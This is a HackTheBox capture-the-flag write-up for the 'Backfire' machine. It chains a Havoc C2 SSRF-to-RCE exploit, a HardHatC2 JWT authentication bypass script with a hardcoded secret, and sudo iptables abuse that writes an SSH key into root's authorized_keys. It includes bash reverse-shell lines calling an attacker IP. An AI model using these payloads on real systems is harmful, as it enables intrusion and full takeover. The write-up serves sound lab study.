---
title: "Backfire HackTheBox Writeup: Havoc C2 Exploitation and SSH Pivoting"
description: >-
  Backfire HackTheBox Medium Linux machine writeup covering Information Leakage
  (Yaotl file), Havoc-C2 Exploitation (Port 40046), SSH Key Creation, Pivoting
  (User: Sergej), with practical enumeration, e
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - backfire
  - information-leakage-yaotl-file
  - havoc-c2-exploitation-port-40046
  - ssh-key-creation
  - pivoting-user-sergej
  - hardhat-exploitation-port-7096
  - hardhat-bypass-authentication
  - hardhat-remote-code-execution
  - sudo-privilege-escalation-iptables
  - penetration-testing
  - privilege-escalation
---

# Backfire

{% embed url="https://app.hackthebox.com/machines/643" %}

{% hint style="warning" %}
**Skills:**

* Information Leakage (Yaotl file)
* Havoc-C2 Exploitation (Port 40046)
* SSH Key Creation
* Pivoting (User: Sergej)
* HardHat Exploitation (Port 7096)
  * HardHat - Bypass Authentication
  * HardHat - Remote Code Execution
* Sudo Privilege Escalation (IPTables)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2802).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2803).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.11.49 -oN allPorts
```

<figure><img src="../../../.gitbook/assets/image (2804).png" alt=""><figcaption></figcaption></figure>

Port version scan with Nmap: (22,443,8000)

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,443,8000 10.10.11.49 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2805).png" alt=""><figcaption></figcaption></figure>

### Port 8000

On port 8000, we find two interesting files:

* `disable_tls.path`
* `havoc.yaotl`

<figure><img src="../../../.gitbook/assets/image (2806).png" alt=""><figcaption></figcaption></figure>

The **havoc.yaotl** file contains two users with their passwords and a domain name:

* **ilya:** `CobaltStr1keSuckz!`
* **sergej:** `1w4nt2sw1tch2h4rdh4tc2`
* **Host:** `backfire.htb`

<figure><img src="../../../.gitbook/assets/image (2807).png" alt=""><figcaption></figcaption></figure>

We add this hostname in our `/etc/hosts` file for easier access.

<figure><img src="../../../.gitbook/assets/image (2808).png" alt="" width="563"><figcaption></figcaption></figure>

The **disable/ tls.path** file contains a patch to disable TLS on the WebSocket management port (40056) in Havoc. This patch replace "wss://" with "ws://" and removes the SSL configuration for both client and server. The author justifies this change by specifying that this port only accepts local connections via SSH forwarding, these reducing security risks. This patch also seems to be an irony on user **sergej**'s quick of work.

<figure><img src="../../../.gitbook/assets/image (2809).png" alt=""><figcaption></figcaption></figure>

## Port 40046 Havoc-C2

{% embed url="https://github.com/thisisveryfunny/CVE-2024-41570-Havoc-C2-RCE" %}

To exploit the SSRF vulnerability in Havoc, we create a `payload.sh` file containing the following code:

```bash
#!/bin/bash
 
bash -i >& /dev/tcp/10.10.14.254/4444 0>&1
```

Next, we set up a web server to host our payload with the following command:

```bash
python3 -m http.server 80
```

We then listen on port 4444 with netcat to receive the reverse connection:

```bash
nc -nlvp 4444
```

We modify the script to include the relevant information, then run the exploit via the following command:

<figure><img src="../../../.gitbook/assets/image (2811).png" alt=""><figcaption></figcaption></figure>

```bash
python3 exploit.py -t https://backfire.htb -i 127.0.0.1 -p 40056
```

**User access:**

The user **ilya** allows you to connect to the target machine.

<figure><img src="../../../.gitbook/assets/image (2810).png" alt=""><figcaption></figcaption></figure>

#### Terminal Stabilization

<pre class="language-bash"><code class="lang-bash">script /dev/null -c bash
Press `Ctrl+Z`, then stabilize the terminal:

stty raw -echo; fg
reset xterm
export TERM=xterm
<strong>export SHELL=bash
</strong>stty rows 44 columns 184
</code></pre>

### Flag user.txt

<figure><img src="../../../.gitbook/assets/{AE475101-4396-469A-BA85-F8A3B0B55636}.png" alt="" width="563"><figcaption></figcaption></figure>

We observe that a cron job evicts our session every 2 minutes. To work around this problem, we will create SSH keys.

### **Creating SSH keys:**

We generate a new SSH key using the following command:

{% code overflow="wrap" %}
```bash
ssh-keygen -t rsa -b 4096 -f ~/.ssh/id_rsa
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{AA9D8671-4A32-4556-A9F3-3289AB78EC50}.png" alt=""><figcaption></figcaption></figure>

We then modify the `authorized_keys` file to add our public key:

{% code overflow="wrap" %}
```bash
echo "YOU KEY" | tee -a ~/.ssh/authorized_keys
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (761).png" alt=""><figcaption></figcaption></figure>

We then connect to the target machine using SSH:

```bash
ssh ilya@backfire.htb
```

<figure><img src="../../../.gitbook/assets/image (762).png" alt=""><figcaption></figcaption></figure>

### **Pivot to user Sergej**

In the directory of user `ilya`, we find a file `hardhat.txt` containing the following message:

> Sergej said he installed HardHatC2 for testing and didn't change the default settings. I hope he prefers Havoc because I don't want to learn another framework C2, and Go

<figure><img src="../../../.gitbook/assets/image (763).png" alt=""><figcaption></figcaption></figure>

We examine the internal ports with the `netstat` command:

```bash
netstat -tuln
```

Ports 5000 and 7096 seem particularly interesting.

<figure><img src="../../../.gitbook/assets/image (764).png" alt=""><figcaption></figcaption></figure>

**Port forwarding :**

We perform port forwarding with SSH to access internal services:

```bash
ssh -L 5000:127.0.0.1:5000 -L 7096:127.0.0.1:7096 ilya@backfire.htb
```

## **Port 7096 - HardHatC2 CMS :**

On port 7096 we find the HardHat CMS.

<figure><img src="../../../.gitbook/assets/{CAF9B213-D2BF-438F-920E-62388C3679DA}.png" alt=""><figcaption></figcaption></figure>

### **HardHat C2 Authentication Bypass**

{% embed url="https://blog.sth.sh/hardhatc2-0-days-rce-authn-bypass-96ba683d9dd7" %}

We use the following script to bypass authentication and create a new user:

```python
import jwt  
import datetime  
import uuid  
import requests  
  
rhost = '127.0.0.1:5000'  
  
# Craft Admin JWT  
secret = "jtee43gt-6543-2iur-9422-83r5w27hgzaq"  
issuer = "hardhatc2.com"  
now = datetime.datetime.utcnow()  
  
expiration = now + datetime.timedelta(days=28)  
payload = {  
"sub": "HardHat_Admin",  
"jti": str(uuid.uuid4()),  
"http://schemas.xmlsoap.org/ws/2005/05/identity/claims/nameidentifier": "1",  
"iss": issuer,  
"aud": issuer,  
"iat": int(now.timestamp()),  
"exp": int(expiration.timestamp()),  
"http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "Administrator"  
}  
  
token = jwt.encode(payload, secret, algorithm="HS256")  
print("Generated JWT:")  
print(token)  
  
# Use Admin JWT to create a new user 'sth_pentest' as TeamLead  
burp0_url = f"https://{rhost}/Login/Register"  
burp0_headers = {  
"Authorization": f"Bearer {token}",  
"Content-Type": "application/json"  
}  
burp0_json = {  
"password": "jordan12345",  
"role": "TeamLead",  
"username": "jordan"  
}  
r = requests.post(burp0_url, headers=burp0_headers, json=burp0_json, verify=False)  
print(r.text)
```

The script generates user `jordan` with role `TeamLead`.

<figure><img src="../../../.gitbook/assets/image (766).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{E9238EDA-497D-4012-8749-D86F6DDA1C96}.png" alt=""><figcaption></figcaption></figure>

### Hardhat C2 (RCE)

On the `ImplantInteract` part, we have access to a terminal. Running the `whoami` command, we see that we are logged in as user `sergej`.

<figure><img src="../../../.gitbook/assets/image (767).png" alt=""><figcaption></figcaption></figure>

We establish a reverse shell for user `sergej` by listening on port 443:

```bash
nc -nlvp 443
```

And let's run the following command to make the reverse connection

```bash
bash -c "bash -i >& /dev/tcp/10.10.14.163/443 0>&1"
```

Once connected, we add our SSH key to `authorized_keys` to be able to easily reconnect:

<figure><img src="../../../.gitbook/assets/{5CF0CBAF-AF14-482B-B5CD-78B0329A1283}.png" alt="" width="563"><figcaption></figcaption></figure>

```bash
echo "your key" | tee -a ~/.ssh/authorized_keys
```

## **Privilege Escalation :**

### **Sudo - IP-Tables**

**Checking sudo rights**

We start by checking the sudo rights available on the machine:

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/{17667C7C-F156-4A91-BD54-F52F5758E629}.png" alt="" width="556"><figcaption></figcaption></figure>

We discover that the user has `sudo` rights without password for the following commands:

* `/usr/sbin/iptables`
* `/usr/sbin/iptables-save`

**Generating an SSH key pair**

We generate an SSH key pair to inject our public key into root's authentication files:

```bash
ssh-keygen  -t ed25519
```

Here is the generated public key:

{% code overflow="wrap" %}
```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAcikYtchlCaD+kDGQOFivZDZ27BZ4QodyiLhBAkTgNl jordan@parrot
```
{% endcode %}

**Public key injection into iptables**

We use the `--comment` field of `iptables` to inject our public key into a rule

{% code overflow="wrap" %}
```bash
sudo /usr/sbin/iptables -A INPUT -i lo -j ACCEPT -m comment --comment $'/nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAcikYtchlCaD+kDGQOFivZDZ27BZ4QodyiLhBAkTgNl jordan@parrot/n'
```
{% endcode %}

We check that the rule has been added:

```bash
 sudo /usr/sbin/iptables -L
```

<figure><img src="../../../.gitbook/assets/image (439).png" alt=""><figcaption></figcaption></figure>

**Save in authorized/\_keys file**

We save the iptables rules in a file which will be used as the root user's `authorized_keys` file:

```bash
sudo /usr/sbin/iptables-save -f /root/.ssh/authorized_keys2
```

**Login as root**

Finally, we can connect via SSH as root:

```bash
ssh root@backfire.htb
```

<figure><img src="../../../.gitbook/assets/image (440).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (441).png" alt="" width="516"><figcaption></figcaption></figure>
